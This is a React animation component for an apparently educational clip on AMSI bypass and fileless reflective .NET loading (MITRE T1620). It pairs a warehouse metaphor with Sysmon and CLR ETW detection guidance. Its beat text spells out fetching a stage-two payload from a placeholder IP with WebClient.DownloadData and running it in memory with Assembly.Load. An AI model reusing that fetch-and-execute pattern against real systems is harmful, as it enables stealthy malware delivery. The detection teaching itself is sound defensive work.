'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';

const FONT = 'ui-monospace, monospace';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'With AMSI blinded, PowerShell pulls 184 KB over HTTPS straight into RAM without touching NTFS disk',
    story: 'The warehouse receiving door stays padlocked at 0.00 kg while an overhead pneumatic glass air-tube drops glowing parts into mid-air.',
    technical: 'WebClient.DownloadData("https://198.51.100.74/assets/stage2.bin") streams 184 KB (Sysmon EID 3, zero Sysmon EID 11).',
  },
  {
    id: 1,
    tag: '02',
    title: '[System.Reflection.Assembly]::Load($bytes) maps an unbacked MEM_PRIVATE RWX PE at 0x000001E4A2100000',
    story: 'Floating components converge over a violet magnetic levitation ring and snap together into a spinning reconnaissance drone.',
    technical: 'ReflectiveLoader parses MZ/PE headers (4D 5A 90 00), resolves relocations and IAT in RAM, and builds a 96 KB CLR heap.',
  },
  {
    id: 2,
    tag: '03',
    title: 'The payload executes strictly inside powershell.exe (PID 5412) while the digital floor scale reads 0.00 kg',
    story: 'Not a single gram ever crosses the warehouse scale, leaving disk-based file scanners completely silent.',
    technical: 'Zero bytes written to NTFS (0 Sysmon EID 11 FileCreate) and no new child executable appears in the process tree.',
  },
  {
    id: 3,
    tag: '04',
    title: 'Sysmon Event ID 3 paired with .NET Runtime ETW Event ID 152 exposes the empty-path fileless load',
    story: 'An emerald optical beam locks onto the untethered hovering drone and flags that it has zero warehouse receipt on file.',
    technical: 'Correlate Sysmon EID 3 (198.51.100.74:443) + DotNETRuntime ETW EID 152 (FullyQualifiedPath = "") + unbacked RWX RAM.',
  },
];

const CAMERAS = [
  { id: 'WIDE', transform: 'scale(1)' },
  { id: '0.00 KG SCALE', transform: 'scale(1.26) translate(115px, -20px)' },
  { id: 'AIR-TUBE DRONE', transform: 'scale(1.28) translate(-5px, -16px)' },
  { id: 'CLR ETW 152', transform: 'scale(1.26) translate(-115px, -18px)' },
];

export function AmsiStep4ReflectiveLoadClip() {
  const build = useCallback(({ root, setBeat }: ClipTimelineApi) => {
    const q = (sel: string) => root.querySelectorAll(sel);
    const tl = gsap.timeline();

    tl.set(q('.amsi4-capsule'), { y: -90, opacity: 0.95 });
    tl.set(q('.amsi4-drone'), { scale: 0.45, opacity: 0, y: -24, transformOrigin: '0px 0px' });
    tl.set(q('.amsi4-beam'), { opacity: 0, scaleX: 0.15, transformOrigin: '165px 38px' });
    tl.set(q('.amsi4-etw-card'), { opacity: 0.35, y: 8 });
    tl.set(q('.amsi4-bar'), { opacity: 0.25, y: 12 });

    tl.addLabel('b0').call(() => setBeat(0), [], 'b0');
    tl.to(q('.amsi4-capsule'), { y: 36, opacity: 1, duration: clipPace.travel, ease: 'power2.inOut' }, 'b0');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b1').call(() => setBeat(1), [], 'b1');
    tl.to(q('.amsi4-capsule'), { opacity: 0, duration: 0.3, ease: 'power2.out' }, 'b1');
    tl.to(q('.amsi4-drone'), { scale: 1, opacity: 1, y: 0, duration: clipPace.teach, ease: 'back.out(1.6)' }, 'b1+=0.15');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b2').call(() => setBeat(2), [], 'b2');
    tl.to(q('.amsi4-drone'), { y: -10, duration: 0.65, yoyo: true, repeat: 1, ease: 'sine.inOut' }, 'b2');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b3').call(() => setBeat(3), [], 'b3');
    tl.to(q('.amsi4-beam'), { opacity: 0.85, scaleX: 1, duration: 0.55, ease: 'power2.out' }, 'b3');
    tl.to(q('.amsi4-etw-card'), { opacity: 1, y: 0, duration: 0.5, ease: 'power2.out' }, 'b3+=0.2');
    tl.to(q('.amsi4-bar'), { opacity: 1, y: 0, duration: clipPace.teach, ease: 'power2.out' }, 'b3+=0.25');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage
      testId="technical-clip-amsi-step4"
      stageLabel="STEP #4"
      mitreId="T1620"
      beats={BEATS}
      cameras={CAMERAS}
      build={build}
    >
      <svg
        viewBox="0 0 1200 640"
        className="block h-full w-full"
        role="img"
        aria-label="Workshop cross-section showing padlocked warehouse door and 0.00 kg digital floor scale on the left, overhead pneumatic glass air-tube streaming 184 KB HTTPS payload into a hovering reflective drone at 0x000001E4A2100000 in the center, and emerald DotNETRuntime ETW Event ID 152 optical sensor catching the empty-path load on the right"
      >
        <defs>
          <linearGradient id="amsi4-wall" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#162033" />
            <stop offset="100%" stopColor="#0a101d" />
          </linearGradient>
          <linearGradient id="amsi4-steel" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#475569" />
            <stop offset="100%" stopColor="#1e293b" />
          </linearGradient>
          <linearGradient id="amsi4-brass" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#fef08a" />
            <stop offset="50%" stopColor="#f59e0b" />
            <stop offset="100%" stopColor="#92400e" />
          </linearGradient>
          <linearGradient id="amsi4-beam" x1="1" y1="0" x2="0" y2="0">
            <stop offset="0%" stopColor="#10b981" stopOpacity="0.82" />
            <stop offset="100%" stopColor="#10b981" stopOpacity="0.08" />
          </linearGradient>
          <pattern id="amsi4-hazard" width="24" height="14" patternUnits="userSpaceOnUse" patternTransform="rotate(-35)">
            <rect width="12" height="14" fill="#f59e0b" />
            <rect x="12" width="12" height="14" fill="#0f172a" />
          </pattern>
          <clipPath id="amsi4-tube-clip">
            <rect x="-44" y="0" width="88" height="196" />
          </clipPath>
        </defs>

        <FilmBackdrop prefix="amsi4" />

        {/* Workshop Backdrop */}
        <rect x="24" y="48" width="1152" height="436" rx="14" fill="url(#amsi4-wall)" stroke="#334155" strokeWidth="2" />
        <line x1="28" y1="74" x2="1172" y2="74" stroke="#334155" strokeWidth="5" />
        <rect x="26" y="424" width="1148" height="58" fill="#0f172a" />
        <rect x="26" y="418" width="1148" height="10" fill="url(#amsi4-hazard)" opacity="0.85" />

        {/* Header */}
        <text x="28" y="30" fill="#94a3b8" fontSize="12" fontFamily={FONT} letterSpacing="0.12em">
          ZERO-DISK HTTPS PULL &amp; REFLECTIVE RAM LOAD · 198.51.100.74:443 (184 KB) → 0x000001E4A2100000
        </text>
        <text x="1172" y="30" textAnchor="end" fill="#c084fc" fontSize="12" fontFamily={FONT}>
          0 BYTES ON NTFS · CLR ETW EID 152
        </text>

        {/* LEFT BAY: Padlocked Warehouse Receiving Door + 0.00 KG Digital Floor Scale */}
        <g transform="translate(56, 126)">
          {/* Steel warehouse door jamb & lintel */}
          <rect x="18" y="0" width="234" height="22" rx="4" fill="url(#amsi4-hazard)" />
          <rect x="26" y="22" width="218" height="196" rx="4" fill="url(#amsi4-steel)" stroke="#64748b" strokeWidth="2.4" />
          <line x1="135" y1="22" x2="135" y2="218" stroke="#0f172a" strokeWidth="4" />
          {/* Door panels */}
          <rect x="42" y="40" width="76" height="62" rx="3" fill="#1e293b" stroke="#475569" />
          <rect x="152" y="40" width="76" height="62" rx="3" fill="#1e293b" stroke="#475569" />
          {/* Chain bar + Heavy Brass Padlock */}
          <rect x="86" y="132" width="98" height="10" rx="4" fill="#cbd5e1" />
          <path d="M 122 132 L 122 118 A 13 13 0 0 1 148 118 L 148 132" fill="none" stroke="#e2e8f0" strokeWidth="5" />
          <rect x="116" y="132" width="38" height="36" rx="5" fill="url(#amsi4-brass)" stroke="#fef08a" strokeWidth="1.6" />
          <circle cx="135" cy="150" r="4" fill="#0f172a" />
          <text x="135" y="198" textAnchor="middle" fill="#cbd5e1" fontSize="9.8" fontWeight="700" fontFamily={FONT}>
            WAREHOUSE DOOR LOCKED
          </text>

          {/* Digital Floor Scale Platform */}
          <rect x="0" y="228" width="270" height="64" rx="8" fill="#052e16" stroke="#10b981" strokeWidth="2.4" />
          <text x="135" y="254" textAnchor="middle" fill="#86efac" fontSize="14.5" fontWeight="800" fontFamily={FONT}>
            FLOOR SCALE: 0.00 KG
          </text>
          <text x="135" y="278" textAnchor="middle" fill="#fde68a" fontSize="9.8" fontWeight="700" fontFamily={FONT}>
            0 Bytes NTFS · No Sysmon EID 11
          </text>
        </g>

        {/* CENTER BAY: Overhead Pneumatic Glass Air-Tube + Mid-Air Levitation Ring + Hovering Drone */}
        <g transform="translate(384, 52)">
          {/* Source label above pneumatic tube */}
          <rect x="52" y="6" width="296" height="44" rx="8" fill="#3b0764" stroke="#a855f7" strokeWidth="2" />
          <text x="200" y="25" textAnchor="middle" fill="#f3e8ff" fontSize="10.8" fontWeight="800" fontFamily={FONT}>
            HTTPS AIR-TUBE · 198.51.100.74:443
          </text>
          <text x="200" y="42" textAnchor="middle" fill="#fde68a" fontSize="9.4" fontFamily={FONT}>
            WebClient.DownloadData (184 KB · Sysmon 3)
          </text>

          {/* Glass pneumatic tube & falling byte capsule */}
          <g transform="translate(200, 50)" clipPath="url(#amsi4-tube-clip)">
            <rect x="-34" y="0" width="68" height="148" fill="#38bdf8" fillOpacity="0.14" stroke="#7dd3fc" strokeWidth="2.4" />
            <rect x="-40" y="4" width="80" height="10" rx="4" fill="#475569" />
            <rect x="-40" y="138" width="80" height="10" rx="4" fill="#a855f7" />
            <g className="amsi4-capsule">
              <rect x="-22" y="42" width="44" height="62" rx="18" fill="#7e22ce" stroke="#e9d5ff" strokeWidth="2" />
              <text x="0" y="70" textAnchor="middle" fill="#fef08a" fontSize="9.2" fontWeight="800" fontFamily={FONT}>
                4D 5A
              </text>
              <text x="0" y="85" textAnchor="middle" fill="#f3e8ff" fontSize="8.5" fontFamily={FONT}>
                184KB
              </text>
            </g>
          </g>

          {/* Mid-Air Hovering Reconnaissance Drone */}
          <g transform="translate(200, 246)">
            <g className="amsi4-drone">
              {/* 4 rotor shrouds & struts */}
              <line x1="-76" y1="-26" x2="76" y2="26" stroke="#94a3b8" strokeWidth="6" strokeLinecap="round" />
              <line x1="-76" y1="26" x2="76" y2="-26" stroke="#94a3b8" strokeWidth="6" strokeLinecap="round" />
              {[
                [-76, -26],
                [76, -26],
                [-76, 26],
                [76, 26],
              ].map(([rx, ry], idx) => (
                <g key={idx} transform={`translate(${rx}, ${ry})`}>
                  <ellipse cx="0" cy="0" rx="24" ry="10" fill="#2e1065" stroke="#c084fc" strokeWidth="2.4" />
                  <circle cx="0" cy="0" r="5" fill="#fbbf24" />
                </g>
              ))}
              {/* Brass gear ring & crimson core */}
              <ellipse cx="0" cy="4" rx="48" ry="18" fill="none" stroke="url(#amsi4-brass)" strokeWidth="5" />
              <polygon points="0,-28 28,0 0,28 -28,0" fill="#450a0a" stroke="#fb7185" strokeWidth="2.4" />
              <circle cx="0" cy="0" r="9" fill="#fb7185" stroke="#fef08a" strokeWidth="1.6" />
              <text x="0" y="-38" textAnchor="middle" fill="#fef08a" fontSize="10.2" fontWeight="800" fontFamily={FONT}>
                REFLECTIVE PE/CLR DRONE
              </text>
            </g>
          </g>

          {/* Mid-air Magnetic Levitation Ring (clearly floating above floor!) */}
          <ellipse cx="200" cy="316" rx="124" ry="20" fill="none" stroke="#a855f7" strokeWidth="5" />
          <ellipse cx="200" cy="316" rx="92" ry="12" fill="none" stroke="#38bdf8" strokeWidth="2" strokeDasharray="8 6" />
          <rect x="44" y="340" width="312" height="24" rx="6" fill="#1e0836" stroke="#a855f7" strokeWidth="1.4" />
          <text x="200" y="356" textAnchor="middle" fill="#e9d5ff" fontSize="9.8" fontWeight="700" fontFamily={FONT}>
            0x000001E4A2100000 · MEM_PRIVATE RWX (UNBACKED)
          </text>
        </g>

        {/* Emerald CLR ETW Optical Catch Beam shining onto hovering drone */}
        <g transform="translate(684, 258)">
          <g className="amsi4-beam">
            <polygon points="165,24 165,52 0,76 0,0" fill="url(#amsi4-beam)" />
          </g>
        </g>

        {/* RIGHT BAY: .NET Runtime ETW EID 152 Optical Sensor Pylon */}
        <g transform="translate(848, 122)">
          <rect x="0" y="0" width="300" height="296" rx="12" fill="url(#amsi4-steel)" stroke="#10b981" strokeWidth="2.4" />
          <rect x="16" y="14" width="268" height="32" rx="6" fill="#052e16" stroke="#10b981" strokeWidth="1.2" />
          <text x="150" y="34" textAnchor="middle" fill="#86efac" fontSize="11.2" fontWeight="700" fontFamily={FONT}>
            OPTICAL SENSOR · CLR ETW 152
          </text>

          {/* Optical lens emitter on left wall */}
          <rect x="-12" y="156" width="16" height="44" rx="4" fill="#10b981" stroke="#a7f3d0" strokeWidth="1.6" />

          <g transform="translate(20, 62)">
            <g className="amsi4-etw-card">
              <rect x="0" y="0" width="260" height="122" rx="8" fill="#052e16" stroke="#34d399" strokeWidth="2" />
              <text x="130" y="26" textAnchor="middle" fill="#86efac" fontSize="11.2" fontWeight="800" fontFamily={FONT}>
                DOTNETRUNTIME EID 152
              </text>
              <text x="130" y="50" textAnchor="middle" fill="#fef08a" fontSize="9.8" fontWeight="700" fontFamily={FONT}>
                FullyQualifiedPath: &quot;&quot; (EMPTY)
              </text>
              <text x="130" y="74" textAnchor="middle" fill="#f8fafc" fontSize="9.6" fontFamily={FONT}>
                PE Base: 0x000001E4A2100000
              </text>
              <text x="130" y="96" textAnchor="middle" fill="#7dd3fc" fontSize="9.6" fontFamily={FONT}>
                CLR Heap: 0x000001E4A2150000
              </text>
              <text x="130" y="114" textAnchor="middle" fill="#fda4af" fontSize="9.2" fontWeight="700" fontFamily={FONT}>
                Unbacked MEM_PRIVATE RWX!
              </text>
            </g>
          </g>

          <rect x="20" y="198" width="260" height="82" rx="8" fill="#090f1a" stroke="#38bdf8" strokeWidth="1.6" />
          <text x="150" y="222" textAnchor="middle" fill="#7dd3fc" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
            CORRELATED NETWORK PROOF
          </text>
          <text x="150" y="244" textAnchor="middle" fill="#f8fafc" fontSize="9.6" fontFamily={FONT}>
            Sysmon EID 3: powershell.exe (5412)
          </text>
          <text x="150" y="266" textAnchor="middle" fill="#fde68a" fontSize="9.6" fontFamily={FONT}>
            → 198.51.100.74:443 (TLS 1.3 · 184 KB)
          </text>
        </g>

        {/* Bottom Forensic Telemetry Bar */}
        <g transform="translate(88, 506)">
          <g className="amsi4-bar">
            <rect x="0" y="0" width="1024" height="90" rx="12" fill="#1e1b4b" stroke="#10b981" strokeWidth="2.4" />
            <rect x="18" y="18" width="166" height="54" rx="8" fill="#052e16" stroke="#34d399" strokeWidth="1.6" />
            <text x="101" y="41" textAnchor="middle" fill="#86efac" fontSize="11.5" fontWeight="800" fontFamily={FONT}>
              SYSMON 3 + 152
            </text>
            <text x="101" y="60" textAnchor="middle" fill="#fde68a" fontSize="10" fontFamily={FONT}>
              MITRE T1620
            </text>
            <text x="204" y="40" fill="#f8fafc" fontSize="13.2" fontWeight="700" fontFamily={FONT}>
              FILELESS HUNT: Correlate Sysmon EID 3 + CLR ETW EID 152 (empty path) + unbacked RWX MZ headers
            </text>
            <text x="204" y="66" fill="#fde68a" fontSize="11.2" fontFamily={FONT}>
              Enforce PowerShell Constrained Language Mode (CLM) + WDAC to block both AMSI patching and Assembly.Load
            </text>
          </g>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
